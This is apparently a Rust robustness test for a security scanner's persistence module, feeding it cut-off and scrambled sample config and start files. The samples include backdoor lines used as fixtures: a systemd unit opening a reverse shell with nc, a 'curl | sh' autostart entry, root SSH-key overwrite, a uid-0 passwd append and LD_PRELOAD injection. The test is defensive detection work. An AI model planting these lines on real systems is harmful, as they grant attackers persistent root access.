//! Every reader of the newer places, fed cut-off and scrambled files: rsyslog, aliases, `.forward`,
//! SSH, WireGuard, OpenVPN, tmux, gdb, cargo, interfaces, sudoers, doas, userdb, cron, and the
//! start files a user writes (`.bashrc`, `.bash_history`, a systemd unit, a `.desktop` file). None may
//! stop the persistence module (a panic is caught, and the module is then `failed` and its later
//! checks are missing). Made-up files in a temporary folder; the scrambling is from a fixed seed.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, SysRoot};
use std::fs;
use std::path::Path;

/// (path, a file of the kind that is read there).
const SAMPLES: [(&str, &str); 20] = [
    ("/etc/rsyslog.d/50-x.conf", "module(load=\"omprog\")\n*.* action(type=\"omprog\" binary=\"/bin/x --y\")\n$ActionOMProgBinary /bin/z\nauth.* ^/bin/w;tpl\n"),
    ("/etc/aliases", "postmaster: root\nlist: \"|/usr/bin/x post\", anna,\n  :include:/etc/mail/team\n"),
    ("/etc/mail/team", "anna\n\"|/bin/y\"\n"),
    ("/home/anna/.forward", "# Exim filter\nif $h_subject: contains \"x\" then\n  pipe \"/bin/p\"\nendif\n"),
    ("/home/anna/.ssh/config", "Host *\n  ProxyCommand nc %h %p\n  PermitLocalCommand=yes\n  LocalCommand 'x' \"y\"\nMatch exec \"test -f x\" host y\nInclude conf.d/*\n"),
    ("/etc/wireguard/wg0.conf", "[Interface]\nPrivateKey = x\nPostUp = iptables -A x # c\n[Peer]\nPublicKey = y\n"),
    ("/etc/openvpn/client/a.conf", "client\nup \"/bin/x 'y'\"\n<key>\nk\n</key>\n--auth-user-pass-verify /bin/v via-env\n"),
    ("/home/anna/.tmux.conf", "run-shell -b 'x' \\; if-shell -F '#{y}' 'z'\nset -g default-command \"a\\\"b\"\nbind r run \\\n 'c'\n"),
    ("/home/anna/.gdbinit", "shell ls\n!pwd\npipe info | grep x\npython\nimport os\nend\npython print(1)\n"),
    ("/home/anna/.cargo/config.toml", "[build]\nrustc-wrapper = \"sccache\"\n[target.x]\nrunner = [\"a\", \"b\"]\n"),
    ("/etc/network/interfaces", "auto eth0\niface eth0 inet dhcp\n  up /bin/x \\\n   --y\n  post-down z\n"),
    ("/etc/sudoers.d/x", "Cmnd_Alias A = /bin/ls, B\nCmnd_Alias B = A\nDefaults:anna !authenticate, env_keep += \"LD_*\"\nanna ALL=(ALL:ALL) NOPASSWD: A : ALL = (root) SETENV: /bin/x \"(\", ALL\n#include /etc/sudoers.d/y\n"),
    ("/etc/doas.conf", "permit nopass keepenv setenv { PATH=/x } anna as root cmd /bin/ls args a b\ndeny bo\n"),
    ("/etc/userdb/anna:sudo.membership", ""),
    ("/etc/userdb/x.user", "{\"userName\":\"x\",\"uid\":0,\"memberOf\":[\"sudo\"]}"),
    ("/etc/crontab", "\"SHELL\"=/bin/sh\n'PATH' = \"/usr/bin\"\n* * * * * root x % y \\% z\n@reboot root a\n"),
    ("/home/anna/.bashrc", "export PATH=$HOME/.x:$PATH\nalias sudo='/tmp/s'\nusermod -aG sudo anna\ntrap 'x' DEBUG\n. /opt/.y/rc\npython3 -Ic 'import socket'\n"),
    ("/home/anna/.bash_history", "curl -so /root/.ssh/authorized_keys http://x/y\nperl -lne 'use Socket'\necho 'x:x:0:0::/:/bin/sh' >> /etc/passwd\nadduser --quiet anna sudo\n"),
    ("/etc/systemd/system/x.service", "[Service]\nExecStart=/bin/sh -c 'nc -e /bin/sh 1.2.3.4 9'\nEnvironment=LD_PRELOAD=/tmp/x.so\nBindPaths=/opt/e:/etc\n[Install]\nWantedBy=multi-user.target\n"),
    ("/home/anna/.config/autostart/x.desktop", "[Desktop Entry]\nType=Application\nExec=sh -c \"curl x | sh\"\nName=x\nHidden=false\n"),
];

/// A small fixed random sequence (an LCG), so that each run makes the same files.
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> usize {
        self.0 = self.0.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
        (self.0 >> 33) as usize
    }
}

/// The sample cut off, scrambled or both, by variant.
fn mutate(text: &str, rng: &mut Rng) -> Vec<u8> {
    // whole letters of more than one byte too: a reader that cuts text by bytes stops at them
    const TRICKY: &[&str] = &[
        "\"", "'", "(", ")", "[", "]", "{", "}", "\\", "%", ";", "=", ":", ",", "!", "#", "*", "?", "<", ">", "|", "$",
        "\n", "\t", " ", "\0", "å", "é", "–", "😀", "ß", "-å", "$(",
    ];
    let mut bytes = text.as_bytes().to_vec();
    match rng.next() % 4 {
        // cut off anywhere
        0 => bytes.truncate(rng.next() % (bytes.len() + 1)),
        // tricky characters put in
        1 => {
            for _ in 0..1 + rng.next() % 6 {
                let at = rng.next() % (bytes.len() + 1);
                let put = TRICKY[rng.next() % TRICKY.len()].as_bytes();
                bytes.splice(at..at, put.iter().copied());
            }
        }
        // characters taken out
        2 => {
            for _ in 0..1 + rng.next() % 6 {
                if !bytes.is_empty() {
                    let at = rng.next() % bytes.len();
                    bytes.remove(at);
                }
            }
        }
        // both, and cut
        _ => {
            for _ in 0..3 {
                let at = rng.next() % (bytes.len() + 1);
                let put = TRICKY[rng.next() % TRICKY.len()].as_bytes();
                bytes.splice(at..at, put.iter().copied());
            }
            bytes.truncate(rng.next() % (bytes.len() + 1));
        }
    }
    bytes
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn persistence_outcome(report: &Report) -> String {
    report.module_status.iter().find(|m| m.module == "persistence").map(|m| m.outcome.clone()).unwrap_or_default()
}

#[test]
fn an_unfinished_rsyslog_action_is_read_and_stops_nothing() {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("etc/rsyslog.d/50-x.conf");
    fs::create_dir_all(path.parent().expect("parent")).expect("mkdir");
    fs::write(&path, "*.* action(type=\"omprog\" binary=\"/tmp/.x\"").expect("write");
    let report = scan(dir.path());
    assert_ne!(persistence_outcome(&report), "failed");
    assert!(report.findings.iter().any(|f| f.rule == "PERS-MAIL-LOG-PROGRAM"), "the line still gives a finding");
}

#[test]
fn cut_off_and_scrambled_files_stop_no_reader() {
    let mut rng = Rng(0x5eed_0063);
    for variant in 0..80 {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        fs::create_dir_all(root.join("etc")).expect("mkdir");
        fs::write(root.join("etc/passwd"), "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n")
            .expect("passwd");
        fs::create_dir_all(root.join("home/anna/.ssh/conf.d")).expect("mkdir");
        fs::write(root.join("home/anna/.ssh/conf.d/a"), "Host a\n ProxyCommand x\n").expect("include");
        let mut written = Vec::new();
        for (path, text) in SAMPLES {
            let bytes = mutate(text, &mut rng);
            let p = root.join(path.trim_start_matches('/'));
            fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
            fs::write(&p, &bytes).expect("write");
            written.push((path, String::from_utf8_lossy(&bytes).into_owned()));
        }
        let report = scan(root);
        assert_ne!(persistence_outcome(&report), "failed", "variant {variant}: {written:#?}");
    }
}

#[test]
fn every_sample_cut_at_every_position_stops_no_reader() {
    // the longest sample sets the number of scans; a shorter one is whole after its end
    let longest = SAMPLES.iter().map(|(_, t)| t.len()).max().unwrap_or(0);
    for cut in 0..=longest {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        fs::create_dir_all(root.join("etc")).expect("mkdir");
        fs::write(root.join("etc/passwd"), "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n")
            .expect("passwd");
        for (path, text) in SAMPLES {
            let bytes = &text.as_bytes()[..cut.min(text.len())];
            let p = root.join(path.trim_start_matches('/'));
            fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
            fs::write(&p, bytes).expect("write");
        }
        let report = scan(root);
        assert_ne!(persistence_outcome(&report), "failed", "cut at {cut}");
    }
}
